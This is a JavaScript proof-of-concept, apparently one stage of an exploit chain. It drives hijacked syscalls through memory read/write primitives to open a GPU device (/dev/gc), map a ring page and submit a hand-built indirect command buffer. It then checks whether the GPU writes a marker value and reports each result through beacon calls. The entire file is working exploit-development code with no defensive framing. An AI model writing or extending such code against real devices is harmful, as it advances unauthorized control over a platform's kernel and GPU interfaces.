// probe491 — does the user IB execute a GPU memory write, observable via gc_mmap?
// R0 open | R1 mmap ring page | R2..R6 place 5-dword WRITE_DATA IB:
//   {0xc0033700, 0x00000200, 0x00044100, 0xf8, 0xCAFEBABE}
// R7 SET 0x28ed | R8 submit | R9 sleep | R10 read mapped VA+0x100
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133, SUBMIT = 0xc0108102;
const IB_LO = 0x00145000, IB_HI = 0x000000f8;
const TGT_LO = 0x00044100, TGT_HI = 0x000000f8; // 0xf800044100 (ring page + 0x100)
const IB = [0xc0033700, 0x00000200, TGT_LO, TGT_HI, 0xCAFEBABE];
let P = 0, F = 0, C = 0, ro = 0, ts = 0, fd = -1, submitBuf = 0, ibRec = 0;
let mapAddr = -1, val = -1, subRet = -2, subErr = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function writeframe(value, lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000); write32(F + 0x3c, 0);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, lo); write32(F + 0x10, hi); write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function setset(reg, value) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0xc0016800); write32(F + 0x08, reg - 0x2000);
  write32(F + 0x0c, value); write32(F + 0x10, 0xc0031000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16); ts = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  write64(ts, 0n); write64(ts + 8, 50000000n);
  submitBuf = malloc(0x10); write32(submitBuf + 0, 0); write32(submitBuf + 4, 1);
  ibRec = malloc(0x10);
  write32(ibRec + 0, 0xc0023f00); write32(ibRec + 4, IB_LO); write32(ibRec + 8, IB_HI); write32(ibRec + 12, 5);
  write64(submitBuf + 8, BigInt(ibRec));
  globalThis.POC_ROUNDS = 12;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R === 1) return [{ rax: 477, address: t.syscall_wrapper, args: [0, 0x4000, 3, 1, fd, 0], tag: 'mmap' }, ER];
  if (R >= 2 && R <= 6) { const i = R - 2; writeframe(IB[i], IB_LO + i * 4, IB_HI); return [FR('w' + i), CL('x' + i), ER]; }
  if (R === 7) { setset(0x28ed, 0x64de0005); return [FR('set'), RD('rs'), CL('xset'), ER]; }
  if (R === 8) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, SUBMIT, submitBuf], tag: 'sub' }, ER];
  if (R === 9) return [{ rax: 240, address: t.syscall_wrapper, args: [ts, 0], tag: 'sleep' }, ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); beacon('P491O', `fd=${fd}`); return false; }
  if (R === 1) { mapAddr = n(v[1]); beacon('P491M', `map=0x${mapAddr.toString(16)}`); return false; }
  if (R === 8) {
    subRet = n(v[1]);
    try { const ep = BigInt.asIntN(64, v[2]); if (ep > 0n) subErr = read_uint32(read_memory(Number(ep), 4, 'P491E'), 0); } catch (e) {}
    return false;
  }
  if (R === 10) {
    try { val = read_uint32(read_memory(mapAddr + 0x100, 4, 'P491V'), 0) >>> 0; } catch (e) { val = -3; }
    beacon('P491A', `val=0x${val.toString(16)}|sub=${subRet}/e${subErr}`);
    return false;
  }
  if (R === 11) { beacon('P491', `map=0x${mapAddr.toString(16)}|val=0x${val.toString(16)}|sub=${subRet}/e${subErr}|ok=${val === 0xCAFEBABE ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
